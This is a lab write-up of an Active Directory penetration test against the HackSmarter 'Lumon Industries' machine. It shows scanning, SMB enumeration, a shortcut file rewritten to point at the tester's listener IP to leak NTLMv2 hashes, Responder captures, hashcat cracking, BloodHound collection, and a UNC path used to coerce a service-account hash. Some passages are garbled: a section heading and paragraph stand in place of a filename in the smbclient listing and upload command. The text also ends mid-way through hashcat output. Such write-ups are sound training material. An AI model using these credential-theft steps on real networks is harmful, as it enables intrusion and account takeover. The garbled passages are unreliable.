---
title: "HackSmarter: Lumon Industries"
description: Full writeup for Lumon Industries on HackSmarter
date: 2026-12-06
tags:
  - hacksmarter
  - AD
image: /assets/img/posts/lumon/cover.png
difficulty: Medium
categories:
  - Writeups
  - HackSmarter
  - AD Exploitation
author: tr3m0x
permalink: /blog/writeups/hsm/lumonindustries/
published: true
---

## Objective and Scope
Lumon Industries will soon be integrating a high-value employee into the organization. In accordance with internal security protocols, a comprehensive penetration test and internal access verification must be conducted prior to full onboarding.

For the purposes of this evaluation, you will be provided the assigned credentials and access permissions corresponding to the subject employee. Your objective is to assess the scope and boundaries of these permissions, ensuring compliance with all Lumon security standards and operational safeguards.

### Starting Credentials

```text
hellyr:H3lenaR!2025
```


## Reconnaissance

### Port Scanning

### Intranet Host

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Lumon]
└─$ sudo rustscan -b 500 -a 10.0.17.122 -- -Pn
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
To scan or not to scan? That is the question.

[~] The config file is expected to be at "/root/.rustscan.toml"
[~] File limit higher than batch size. Can increase speed by increasing batch size '-b 924'.
Open 10.0.17.122:80
Open 10.0.17.122:135
Open 10.0.17.122:139
Open 10.0.17.122:443
Open 10.0.17.122:445
Open 10.0.17.122:3389
Open 10.0.17.122:5985
Open 10.0.17.122:49671
Open 10.0.17.122:49688
[~] Starting Script(s)
[>] Running script "nmap -vvv -p {{port}} -{{ipversion}} {{ip}} -Pn" on ip 10.0.17.122
Depending on the complexity of the script, results may take some time to appear.
[~] Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-06 14:33 +0000
mass_dns: Using DNS server 127.0.0.53
Initiating Parallel DNS resolution of 1 host. at 14:33
mass_dns: 0.00s 1/1 [#: 1, OK: 0, NX: 1, DR: 0, SF: 0, TR: 1, SY: 0]
Completed Parallel DNS resolution of 1 host. at 14:33, 0.50s elapsed
Initiating SYN Stealth Scan at 14:33
Scanning 10.0.17.122 [9 ports]
Discovered open port 135/tcp on 10.0.17.122
Discovered open port 3389/tcp on 10.0.17.122
Discovered open port 443/tcp on 10.0.17.122
Discovered open port 80/tcp on 10.0.17.122
Discovered open port 49671/tcp on 10.0.17.122
Discovered open port 445/tcp on 10.0.17.122
Discovered open port 139/tcp on 10.0.17.122
Discovered open port 5985/tcp on 10.0.17.122
Discovered open port 49688/tcp on 10.0.17.122
Completed SYN Stealth Scan at 14:33, 0.13s elapsed (9 total ports)
Nmap scan report for 10.0.17.122
Host is up, received user-set (0.11s latency).
Scanned at 2026-12-06 14:33:51 UTC for 0s

PORT      STATE SERVICE       REASON
80/tcp    open  http          syn-ack ttl 126
135/tcp   open  msrpc         syn-ack ttl 126
139/tcp   open  netbios-ssn   syn-ack ttl 126
443/tcp   open  https         syn-ack ttl 126
445/tcp   open  microsoft-ds  syn-ack ttl 126
3389/tcp  open  ms-wbt-server syn-ack ttl 126
5985/tcp  open  wsman         syn-ack ttl 126
49671/tcp open  unknown       syn-ack ttl 126
49688/tcp open  unknown       syn-ack ttl 126

Read data files from: /usr/share/nmap
Nmap done: 1 IP address (1 host up) scanned in 0.67 seconds
           Raw packets sent: 9 (396B) | Rcvd: 9 (396B)
```

### Domain Controller (DC01)
```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Lumon]
└─$ sudo rustscan -b 500 -a 10.0.24.49 -- -Pn
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
TreadStone was here 🚀

[~] The config file is expected to be at "/root/.rustscan.toml"
[~] File limit higher than batch size. Can increase speed by increasing batch size '-b 924'.
Open 10.0.24.49:53
Open 10.0.24.49:88
Open 10.0.24.49:135
Open 10.0.24.49:139
Open 10.0.24.49:389
Open 10.0.24.49:445
Open 10.0.24.49:464
Open 10.0.24.49:593
Open 10.0.24.49:636
Open 10.0.24.49:3268
Open 10.0.24.49:3269
Open 10.0.24.49:3389
Open 10.0.24.49:9389
Open 10.0.24.49:49664
Open 10.0.24.49:49666
Open 10.0.24.49:49668
Open 10.0.24.49:49677
Open 10.0.24.49:49678
Open 10.0.24.49:49676
Open 10.0.24.49:49696
Open 10.0.24.49:49711
Open 10.0.24.49:49752
Open 10.0.24.49:53048
[~] Starting Script(s)
[>] Running script "nmap -vvv -p {{port}} -{{ipversion}} {{ip}} -Pn" on ip 10.0.24.49
Depending on the complexity of the script, results may take some time to appear.
[~] Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-06 14:32 +0000
mass_dns: Using DNS server 127.0.0.53
Initiating Parallel DNS resolution of 1 host. at 14:32
mass_dns: 0.00s 1/1 [#: 1, OK: 0, NX: 1, DR: 0, SF: 0, TR: 1, SY: 0]
Completed Parallel DNS resolution of 1 host. at 14:32, 0.50s elapsed
Initiating SYN Stealth Scan at 14:32
Scanning 10.0.24.49 [23 ports]
Discovered open port 3389/tcp on 10.0.24.49
Discovered open port 445/tcp on 10.0.24.49
Discovered open port 53/tcp on 10.0.24.49
Discovered open port 139/tcp on 10.0.24.49
Discovered open port 49666/tcp on 10.0.24.49
Discovered open port 636/tcp on 10.0.24.49
Discovered open port 53048/tcp on 10.0.24.49
Discovered open port 135/tcp on 10.0.24.49
Discovered open port 464/tcp on 10.0.24.49
Discovered open port 3269/tcp on 10.0.24.49
Discovered open port 9389/tcp on 10.0.24.49
Discovered open port 88/tcp on 10.0.24.49
Discovered open port 593/tcp on 10.0.24.49
Discovered open port 49664/tcp on 10.0.24.49
Discovered open port 49711/tcp on 10.0.24.49
Discovered open port 389/tcp on 10.0.24.49
Discovered open port 49677/tcp on 10.0.24.49
Discovered open port 49752/tcp on 10.0.24.49
Discovered open port 49668/tcp on 10.0.24.49
Discovered open port 49676/tcp on 10.0.24.49
Discovered open port 49696/tcp on 10.0.24.49
Discovered open port 3268/tcp on 10.0.24.49
Discovered open port 49678/tcp on 10.0.24.49
Completed SYN Stealth Scan at 14:32, 0.63s elapsed (23 total ports)
Nmap scan report for 10.0.24.49
Host is up, received user-set (0.36s latency).
Scanned at 2026-12-06 14:32:22 UTC for 1s

PORT      STATE SERVICE          REASON
53/tcp    open  domain           syn-ack ttl 126
88/tcp    open  kerberos-sec     syn-ack ttl 126
135/tcp   open  msrpc            syn-ack ttl 126
139/tcp   open  netbios-ssn      syn-ack ttl 126
389/tcp   open  ldap             syn-ack ttl 126
445/tcp   open  microsoft-ds     syn-ack ttl 126
464/tcp   open  kpasswd5         syn-ack ttl 126
593/tcp   open  http-rpc-epmap   syn-ack ttl 126
636/tcp   open  ldapssl          syn-ack ttl 126
3268/tcp  open  globalcatLDAP    syn-ack ttl 126
3269/tcp  open  globalcatLDAPssl syn-ack ttl 126
3389/tcp  open  ms-wbt-server    syn-ack ttl 126
9389/tcp  open  adws             syn-ack ttl 126
49664/tcp open  unknown          syn-ack ttl 126
49666/tcp open  unknown          syn-ack ttl 126
49668/tcp open  unknown          syn-ack ttl 126
49676/tcp open  unknown          syn-ack ttl 126
49677/tcp open  unknown          syn-ack ttl 126
49678/tcp open  unknown          syn-ack ttl 126
49696/tcp open  unknown          syn-ack ttl 126
49711/tcp open  unknown          syn-ack ttl 126
49752/tcp open  unknown          syn-ack ttl 126
53048/tcp open  unknown          syn-ack ttl 126

Read data files from: /usr/share/nmap
Nmap done: 1 IP address (1 host up) scanned in 1.17 seconds
           Raw packets sent: 23 (1.012KB) | Rcvd: 23 (1.012KB)
```

### Credential Validation

The supplied credentials were valid on both hosts, confirming that the account could authenticate across the intranet server and the domain controller.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Lumon]
└─$ nxc smb hosts.txt -u 'hellyr' -p 'H3lenaR!2025' --continue-on-success
SMB         10.0.24.49      445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:lumons.hacksmarter) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.0.17.122     445    INTRANET         [*] Windows 11 / Server 2025 Build 26100 x64 (name:INTRANET) (domain:lumons.hacksmarter) (signing:False) (SMBv1:False)
SMB         10.0.24.49      445    DC01             [+] lumons.hacksmarter\hellyr:H3lenaR!2025
SMB         10.0.17.122     445    INTRANET         [+] lumons.hacksmarter\hellyr:H3lenaR!2025
Running nxc against 2 targets ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:00
```


### SMB Share Enumeration

The account could read the `MDRepo` share on the intranet host. The domain controller exposed the standard `NETLOGON` and `SYSVOL` shares.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Lumon]
└─$ nxc smb hosts.txt -u 'hellyr' -p 'H3lenaR!2025' --shares
SMB         10.0.24.49      445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:lumons.hacksmarter) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.0.17.122     445    INTRANET         [*] Windows 11 / Server 2025 Build 26100 x64 (name:INTRANET) (domain:lumons.hacksmarter) (signing:False) (SMBv1:False)
SMB         10.0.24.49      445    DC01             [+] lumons.hacksmarter\hellyr:H3lenaR!2025
SMB         10.0.17.122     445    INTRANET         [+] lumons.hacksmarter\hellyr:H3lenaR!2025
SMB         10.0.17.122     445    INTRANET         [*] Enumerated shares
SMB         10.0.17.122     445    INTRANET         Share           Permissions            Remark
SMB         10.0.17.122     445    INTRANET         -----           -----------            ------
SMB         10.0.17.122     445    INTRANET         ADMIN$                                 Remote Admin
SMB         10.0.17.122     445    INTRANET         C$                                     Default share
SMB         10.0.17.122     445    INTRANET         IPC$            READ                   Remote IPC
SMB         10.0.17.122     445    INTRANET         MDRepo          READ,WRITE
SMB         10.0.24.49      445    DC01             [*] Enumerated shares
SMB         10.0.24.49      445    DC01             Share           Permissions            Remark
SMB         10.0.24.49      445    DC01             -----           -----------            ------
SMB         10.0.24.49      445    DC01             ADMIN$                                 Remote Admin
SMB         10.0.24.49      445    DC01             C$                                     Default share
SMB         10.0.24.49      445    DC01             IPC$            READ                   Remote IPC
SMB         10.0.24.49      445    DC01             NETLOGON        READ                   Logon server share
SMB         10.0.24.49      445    DC01             SYSVOL          READ                   Logon server share
```

### Intranet Web Application

The intranet website had a login page and the creds we got works but it's not a privileged user.

Tries things like manipulating the cookie but it was rejected so the signing was working.

![web_1](/assets/img/posts/lumon/web_first.png)

### Inspecting the `MDRepo` Share

The writable `MDRepo` share contained a shortcut to the intranet login page and a PDF document. I downloaded both files for inspection.
```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Lumon]
└─$ impacket-smbclient hellyr:'H3lenaR!2025'@10.0.17.122
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

Type help for list of commands
# use MDRepo
# ls
drw-rw-rw-          0  Sun Oct 12 19:01:45 2025 .
drw-rw-rw-          0  Sun Oct 12 16:40:05 2025 ..
-rw-rw-rw-        131  Sun Oct 12 17:57:18 2025 ### NTLM Credential Capture Through the Shortcut

The shortcut referenced the internal intranet login page. I modified it to reference a file on my listener, then uploaded the modified shortcut back to the writable share. When the intranet host accessed it, the connection exposed an NTLMv2 challenge-response for the `harmonyc` account.
-rw-rw-rw-     539001  Sun Oct 12 19:02:10 2025 Lumons_International.pdf
# mget *z
[*] Downloading ### NTLM Credential Capture Through the Shortcut

The shortcut referenced the internal intranet login page. I modified it to reference a file on my listener, then uploaded the modified shortcut back to the writable share. When the intranet host accessed it, the connection exposed an NTLMv2 challenge-response for the `harmonyc` account.
[*] Downloading Lumons_International.pdf
```

### Reviewing the PDF

![pdf](/assets/img/posts/lumon/pdf_1.png)


### NTLM Credential Capture Through the Shortcut

The shortcut referenced the internal intranet login page. I modified it to reference a file on my listener, then uploaded the modified shortcut back to the writable share. When users access it, their ntlm hashes will be exposed.

```text
[{000214A0-0000-0000-C000-000000000046}]
Prop3=19,11
[InternetShortcut]
IDList=
URL=https://intranet.lumons.hacksmarter/login
```



```text
[InternetShortcut]
URL=file://10.200.134.71/leak/leak.html
```

The file was generated with `ntlm-theft`.

```zsh
└─$ impacket-smbclient hellyr:'H3lenaR!2025'@10.0.17.122
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

Type help for list of commands
# use MDRepo
# put openme/### NTLM Credential Capture Through the Shortcut
```

### Capturing and Cracking the NTLMv2 Response

I started Responder on the VPN interface and waited.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Lumon]
└─$ sudo responder -I tun0 -wv
                                         __
  .----.-----.-----.-----.-----.-----.--|  |.-----.----.
  |   _|  -__|__ --|  _  |  _  |     |  _  ||  -__|   _|
  |__| |_____|_____|   __|_____|__|__|_____||_____|__|
                   |__|

[+] You don't have an IPv6 address assigned on tun0.

[*] Tips jar:
    USDT -> 0xCc98c1D3b8cd9b717b5257827102940e4E17A19A
    BTC  -> bc1q9360jedhhmps5vpl3u05vyg4jryrl52dmazz49

[+] Poisoners:
    LLMNR                      [ON]
    NBT-NS                     [ON]
    MDNS                       [ON]
    DNS                        [ON]
    DHCP                       [OFF]
    DHCPv6                     [OFF]

[+] Servers:
    HTTP server                [ON]
    HTTPS server               [ON]
    WPAD proxy                 [ON]
    Auth proxy                 [OFF]
    SMB server                 [ON]
    Kerberos server            [ON]
    SQL server                 [ON]
    FTP server                 [ON]
    IMAP server                [ON]
    POP3 server                [ON]
    SMTP server                [ON]
    DNS server                 [OFF]
    LDAP server                [ON]
    MQTT server                [ON]
    RDP server                 [ON]
    DCE-RPC server             [ON]
    WinRM server               [ON]
    SNMP server                [ON]

[+] HTTP Options:
    Always serving EXE         [OFF]
    Serving EXE                [OFF]
    Serving HTML               [OFF]
    Upstream Proxy             [OFF]

[+] Poisoning Options:
    Analyze Mode               [OFF]
    Force WPAD auth            [OFF]
    Force Basic Auth           [OFF]
    Force LM downgrade         [OFF]
    Force ESS downgrade        [OFF]

[+] Generic Options:
    Responder NIC              [tun0]
    Responder IP               [10.200.134.71]
    Responder IPv6             [::1]
    Challenge set              [random]
    Don't Respond To Names     ['ISATAP', 'ISATAP.LOCAL']
    Don't Respond To MDNS TLD  ['_DOSVC']
    TTL for poisoned response  [default]

[+] Current Session Variables:
    Responder Machine Name     [WIN-O1V84EP1WE5]
    Responder Domain Name      [59AJ.LOCAL]
    Responder DCE-RPC Port     [46435]

[*] Version: Responder 3.2.2.0
[*] Author: Laurent Gaffie, <lgaffie@secorizon.com>

[+] Listening for events...

[SMB] NTLMv2-SSP Client   : 10.0.17.122
[SMB] NTLMv2-SSP Username : LUMONS\harmonyc
[SMB] NTLMv2-SSP Hash     : harmonyc::LUMONS:1444930c[REDACTED]:[REDACTED]
```


Cracking the hash against rockyou. 

```zsh
└─$ hashcat 'harmonyc::LUMONS:d4e93cea[REDACTED]:[REDACTED]' /usr/share/wordlists/rockyou.txt
hashcat (v7.1.2) starting in autodetect mode

Successfully initialized the NVIDIA main driver CUDA runtime library.

Failed to initialize NVIDIA RTC library.

* Device #1: CUDA SDK Toolkit not installed or incorrectly installed.
             CUDA SDK Toolkit required for proper device support and utilization.
             For more information, see: https://hashcat.net/faq/wrongdriver
             Falling back to OpenCL runtime.

nvmlDeviceGetFanSpeed(): Not Supported

OpenCL API (OpenCL 3.0 CUDA 13.2.88) - Platform #1 [NVIDIA Corporation]
=======================================================================
* Device #01: NVIDIA GeForce RTX 3060 Laptop GPU, 5806/5806 MB (1451 MB allocatable), 30MCU

Hash-mode was not specified with -m. Attempting to auto-detect hash mode.
The following mode was auto-detected as the only one matching your input hash:

5600 | NetNTLMv2 | Network Protocol

NOTE: Auto-detect is best effort. The correct hash-mode is NOT guaranteed!
Do NOT report auto-detect issues unless you are certain of the hash type.

Minimum password length supported by kernel: 0
Maximum password length supported by kernel: 256
Minimum salt length supported by kernel: 0
Maximum salt length supported by kernel: 256

Hashes: 1 digests; 1 unique digests, 1 unique salts
Bitmaps: 16 bits, 65536 entries, 0x0000ffff mask, 262144 bytes, 5/13 rotates
Rules: 1

Optimizers applied:
* Zero-Byte
* Not-Iterated
* Single-Hash
* Single-Salt

ATTENTION! Pure (unoptimized) backend kernels selected.
Pure kernels can crack longer passwords, but drastically reduce performance.
If you want to switch to optimized kernels, append -O to your commandline.
See the above message to find out about the exact limits.

Watchdog: Temperature abort trigger set to 90c

Host memory allocated for this attack: 904 MB (5016 MB free)

Dictionary cache hit:
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344385
* Bytes.....: 139921507
* Keyspace..: 14344385

HARMONYC::LUMONS:d4e93cea[REDACTED]:[REDACTED]

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 5600 (NetNTLMv2)
Hash.Target......: HARMONYC::LUMONS:d4e93cea[REDACTED]:[REDACTED]
Time.Started.....: Sun Dec  6 16:01:41 2026 (1 sec)
Time.Estimated...: Sun Dec  6 16:01:42 2026 (0 secs)
Kernel.Feature...: Pure Kernel (password length 0-256 bytes)
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#01........: 24068.5 kH/s (2.69ms) @ Accel:762 Loops:1 Thr:64 Vec:1
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 8778240/14344385 (61.20%)
Rejected.........: 0/8778240 (0.00%)
Restore.Point....: 7315200/14344385 (51.00%)
Restore.Sub.#01..: Salt:0 Amplifier:0-1 Iteration:0-1
Candidate.Engine.: Device Generator
Candidates.#01...: iopolux285 -> dar&spacemonkey
Hardware.Mon.#01.: Temp: 40c Util: 21% Core:1425MHz Mem:7001MHz Bus:8

Started: Sun Dec  6 16:01:41 2026
Stopped: Sun Dec  6 16:01:42 2026
```


## Active Directory Enumeration

### BloodHound Data Collection

the server foces ssl so we will use --ldaps with rusthound

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Lumon]
└─$ rusthound-ce -i 10.0.24.49 -u harmonyc -p '[REDACTED]' -c All -z --domain lumons.hacksmarter -f dc01.lumons.hacksmarter --ldaps
---------------------------------------------------
Initializing RustHound-CE at 15:06:23 on 12/06/26
Version 2.5.53 powered by @g0h4n_0
---------------------------------------------------

[2026-12-06T15:06:23Z INFO  rusthound_ce::args] Verbosity level: Info
[2026-12-06T15:06:23Z INFO  rusthound_ce::args] Collection method: All
[2026-12-06T15:06:23Z INFO  rusthound_ce::args] Domain: "lumons.hacksmarter"
[2026-12-06T15:06:23Z INFO  rusthound_ce::args] Username: Some("harmonyc")
[2026-12-06T15:06:23Z INFO  rusthound_ce::args] Output path: "./"
[2026-12-06T15:06:23Z INFO  rusthound_ce::args] Transport: Ldap
[2026-12-06T15:06:24Z INFO  rusthound_ce::transport::ldap] Connected to LUMONS.HACKSMARTER Active Directory on LDAP!
[2026-12-06T15:06:24Z INFO  rusthound_ce::transport::ldap] Ldap filter : (objectClass=*)
[2026-12-06T15:06:36Z INFO  rusthound_ce::transport::ldap] All data collected for NamingContext CN=Schema,CN=Configuration,DC=lumons,DC=hacksmarter
[2026-12-06T15:06:36Z INFO  rusthound_ce::transport::ldap] Ldap filter : (objectClass=*)
[2026-12-06T15:06:38Z INFO  rusthound_ce::transport::ldap] All data collected for NamingContext DC=lumons,DC=hacksmarter
[2026-12-06T15:06:38Z INFO  rusthound_ce::transport::ldap] Ldap filter : (objectClass=*)
[2026-12-06T15:06:39Z INFO  rusthound_ce::transport::ldap] All data collected for NamingContext DC=DomainDnsZones,DC=lumons,DC=hacksmarter
[2026-12-06T15:06:39Z INFO  rusthound_ce::transport::ldap] Ldap filter : (objectClass=*)
[2026-12-06T15:06:39Z INFO  rusthound_ce::transport::ldap] All data collected for NamingContext DC=ForestDnsZones,DC=lumons,DC=hacksmarter
[2026-12-06T15:06:39Z INFO  rusthound_ce::transport::ldap] Ldap filter : (objectClass=*)
[2026-12-06T15:06:47Z INFO  rusthound_ce::transport::ldap] All data collected for NamingContext CN=Configuration,DC=lumons,DC=hacksmarter
[2026-12-06T15:06:47Z INFO  rusthound_ce::api] Starting the Active Directory objects parsing...
⡀ Parsing Active Directory objects: 46%                                                                                                                      [2026-12-06T15:06:47Z INFO  rusthound_ce::objects::domain] MachineAccountQuota: 10
⢀ Parsing Active Directory objects: 46%                                                                                                                      [2026-12-06T15:06:47Z INFO  rusthound_ce::objects::enterpriseca] Found 11 enabled certificate templates
[2026-12-06T15:06:47Z INFO  rusthound_ce::api] Parsing Active Directory objects finished!
[2026-12-06T15:06:47Z INFO  rusthound_ce::json::checker] Starting checker to replace some values...
[2026-12-06T15:06:47Z INFO  rusthound_ce::json::checker] Checking and replacing some values finished!
[2026-12-06T15:06:47Z INFO  rusthound_ce::modules::session] [sessions] 2 active target(s) after expiry/enabled filter
[2026-12-06T15:06:49Z WARN  rusthound_ce::modules::session] [DC01.LUMONS.HACKSMARTER] SRVSVC rc=5 ACCESS_DENIED (hardened / non-admin)
[2026-12-06T15:06:49Z WARN  rusthound_ce::modules::session] [DC01.LUMONS.HACKSMARTER] WKSSVC rc=5 (local admin required)
[2026-12-06T15:06:49Z WARN  rusthound_ce::modules::session] DC01.LUMONS.HACKSMARTER WINREG: protocol: open \winreg: SMB2 status 0xc00000ac for command 0x0005 (RemoteRegistry stopped?)
[2026-12-06T15:06:49Z WARN  rusthound_ce::modules::session] [INTRANET.LUMONS.HACKSMARTER] SRVSVC rc=5 ACCESS_DENIED (hardened / non-admin)
[2026-12-06T15:06:49Z WARN  rusthound_ce::modules::session] [INTRANET.LUMONS.HACKSMARTER] WKSSVC rc=5 (local admin required)
[2026-12-06T15:06:49Z WARN  rusthound_ce::modules::session] INTRANET.LUMONS.HACKSMARTER WINREG: protocol: open \winreg: SMB2 status 0xc00000ac for command 0x0005 (RemoteRegistry stopped?)
[2026-12-06T15:06:49Z INFO  rusthound_ce::modules::session] [sessions] 0 session(s) enumerated in total across 2 host(s)
[2026-12-06T15:06:49Z INFO  rusthound_ce::modules] Starting ESC8 web enrollment probe on 1 CA(s)...
[2026-12-06T15:07:04Z INFO  rusthound_ce::modules::gpo::sysvol] [gpo] collected directives from 1 GPO(s) on dc01.lumons.hacksmarter SYSVOL
[2026-12-06T15:07:04Z INFO  rusthound_ce::modules] [gpo] mapping 1 GPO(s) to GPOChanges / UserRights
[2026-12-06T15:07:04Z INFO  rusthound_ce::modules::localgroup] [localgroups] 2 active target(s) after expiry/enabled filter
[2026-12-06T15:07:08Z WARN  rusthound_ce::modules::localgroup] INTRANET.LUMONS.HACKSMARTER SamrConnect2: opnum 57: nca_s_fault_access_denied: the RPC call was refused before SAMR ran.                         On Win10 1607 / Server 2016 and later the default descriptor grants                         remote SAM to local Administrators only, so a plain domain user is                         denied on a member host. Use an account that is local admin on the                         target, or collect this host's local group membership from GPO instead
[2026-12-06T15:07:08Z INFO  rusthound_ce::modules::localgroup] [localgroups] 3 edge(s) across 2 host(s)
[2026-12-06T15:07:08Z INFO  rusthound_ce::modules::webclient] [webclient] 2 active target(s) after expiry/enabled filter
[2026-12-06T15:07:09Z INFO  rusthound_ce::modules::webclient] [webclient] WebClient running on 0/2 probed host(s)
[2026-12-06T15:07:09Z INFO  rusthound_ce::modules::registry] [careg] reading CA registry over MS-RRP on 1 of 1 CA(s)
[2026-12-06T15:07:12Z INFO  rusthound_ce::modules::registry] [careg] EditFlags collected on 1 CA(s)
[2026-12-06T15:07:12Z INFO  rusthound_ce::json::maker::common] 28 users parsed!
[2026-12-06T15:07:12Z INFO  rusthound_ce::json::maker::common] 68 groups parsed!
[2026-12-06T15:07:12Z INFO  rusthound_ce::json::maker::common] 2 computers parsed!
[2026-12-06T15:07:12Z INFO  rusthound_ce::json::maker::common] 12 ous parsed!
[2026-12-06T15:07:12Z INFO  rusthound_ce::json::maker::common] 1 domains parsed!
[2026-12-06T15:07:12Z INFO  rusthound_ce::json::maker::common] 3 gpos parsed!
[2026-12-06T15:07:12Z INFO  rusthound_ce::json::maker::common] 76 containers parsed!
[2026-12-06T15:07:12Z INFO  rusthound_ce::json::maker::common] 1 ntauthstores parsed!
[2026-12-06T15:07:12Z INFO  rusthound_ce::json::maker::common] 1 aiacas parsed!
[2026-12-06T15:07:12Z INFO  rusthound_ce::json::maker::common] 1 rootcas parsed!
[2026-12-06T15:07:12Z INFO  rusthound_ce::json::maker::common] 1 enterprisecas parsed!
[2026-12-06T15:07:12Z INFO  rusthound_ce::json::maker::common] 33 certtemplates parsed!
[2026-12-06T15:07:12Z INFO  rusthound_ce::json::maker::common] 3 issuancepolicies parsed!
[2026-12-06T15:07:12Z INFO  rusthound_ce::json::maker::common] 1 sites parsed!
[2026-12-06T15:07:12Z INFO  rusthound_ce::json::maker::common] 1 siteservers parsed!
[2026-12-06T15:07:12Z INFO  rusthound_ce::json::maker::common] .//20261206150712_lumons-hacksmarter_rusthound-ce.zip created!

RustHound-CE Enumeration Completed at 15:07:12 on 12/06/26! Happy Graphing!
```


![bh_1](/assets/img/posts/lumon/bh1.png)

The BloodHound graph showed that `harmonyc` belonged to an administrative group. I checked the intranet application to determine what administrative functionality this access exposed.

![Admin_panel](/assets/img/posts/lumon/Admin_panel.png)

### Exploring the Intranet Administration Panel


![Admin_Terminal](/assets/img/posts/lumon/Admin_Terminal.png)

The web terminal did not expose anything useful, so I examined the other features in the administration panel.

The panel included a server-ping feature that accepted user-supplied input. Testing this functionality revealed command injection, and the command executed under the `IntranetSvc` service account. My initial reverse-shell attempts were detected by Defender, so I switched to testing the file-browsing functionality.

![ping_server_cmd_inj](/assets/img/posts/lumon/ping_server_cmd_inj.png)


I pointed the file browser at a share hosted on my machine. 

```text
\\10.200.134.71\fake
```

![file_browse](/assets/img/posts/lumon/file_browse.png)

responder 

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Lumon]
└─$ sudo responder -I tun0 -wv
                                         __
  .----.-----.-----.-----.-----.-----.--|  |.-----.----.
  |   _|  -__|__ --|  _  |  _  |     |  _  ||  -__|   _|
  |__| |_____|_____|   __|_____|__|__|_____||_____|__|
                   |__|

[+] You don't have an IPv6 address assigned on tun0.

[*] Tips jar:
    USDT -> 0xCc98c1D3b8cd9b717b5257827102940e4E17A19A
    BTC  -> bc1q9360jedhhmps5vpl3u05vyg4jryrl52dmazz49

[+] Poisoners:
    LLMNR                      [ON]
    NBT-NS                     [ON]
    MDNS                       [ON]
    DNS                        [ON]
    DHCP                       [OFF]
    DHCPv6                     [OFF]

[+] Servers:
    HTTP server                [ON]
    HTTPS server               [ON]
    WPAD proxy                 [ON]
    Auth proxy                 [OFF]
    SMB server                 [ON]
    Kerberos server            [ON]
    SQL server                 [ON]
    FTP server                 [ON]
    IMAP server                [ON]
    POP3 server                [ON]
    SMTP server                [ON]
    DNS server                 [OFF]
    LDAP server                [ON]
    MQTT server                [ON]
    RDP server                 [ON]
    DCE-RPC server             [ON]
    WinRM server               [ON]
    SNMP server                [ON]

[+] HTTP Options:
    Always serving EXE         [OFF]
    Serving EXE                [OFF]
    Serving HTML               [OFF]
    Upstream Proxy             [OFF]

[+] Poisoning Options:
    Analyze Mode               [OFF]
    Force WPAD auth            [OFF]
    Force Basic Auth           [OFF]
    Force LM downgrade         [OFF]
    Force ESS downgrade        [OFF]

[+] Generic Options:
    Responder NIC              [tun0]
    Responder IP               [10.200.134.71]
    Responder IPv6             [::1]
    Challenge set              [random]
    Don't Respond To Names     ['ISATAP', 'ISATAP.LOCAL']
    Don't Respond To MDNS TLD  ['_DOSVC']
    TTL for poisoned response  [default]

[+] Current Session Variables:
    Responder Machine Name     [WIN-SN6PMK3NOVB]
    Responder Domain Name      [QZ8R.LOCAL]
    Responder DCE-RPC Port     [45701]

[*] Version: Responder 3.2.2.0
[*] Author: Laurent Gaffie, <lgaffie@secorizon.com>

[+] Listening for events...

[SMB] NTLMv2-SSP Client   : 10.0.17.122
[SMB] NTLMv2-SSP Username : LUMONS\IntranetSvc
[SMB] NTLMv2-SSP Hash     : IntranetSvc::LUMONS:12558896[REDACTED]:[REDACTED]
```


```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Lumon]
└─$ hashcat 'IntranetSvc::LUMONS:12558896[REDACTED]:[REDACTED]' /usr/share/wordlists/rockyou.txt
hashcat (v7.1.2) starting in autodetect mode

Successfully initialized the NVIDIA main driver CUDA runtime library.

Failed to initialize NVIDIA RTC library.

* Device #1: CUDA SDK Toolkit not installed or incorrectly installed.
             CUDA SDK Toolkit required for proper device support and utilization.
             For more information, see: https://hashcat.net/faq/wrongdriver
             Falling back to OpenCL runtime.

nvmlDeviceGetFanSpeed(): Not Supported

OpenCL API (OpenCL 3.0 CUDA 13.2.88) - Platform #1 [NVIDIA Corporation]
=======================================================================
* Device #01: NVIDIA GeForce RTX 3060 Laptop GPU, 5806/5806 MB (1451 MB allocatable), 30MCU

Hash-mode was not specified with -m. Attempting to auto-detect hash mode.
The following mode was auto-detected as the only one matching your input hash:

5600 | NetNTLMv2 | Network Protocol

NOTE: Auto-detect is best effort. The correct hash-mode is NOT guaranteed!
Do NOT report auto-detect issues unless you are certain of the hash type.

Minimum password length supported by kernel: 0
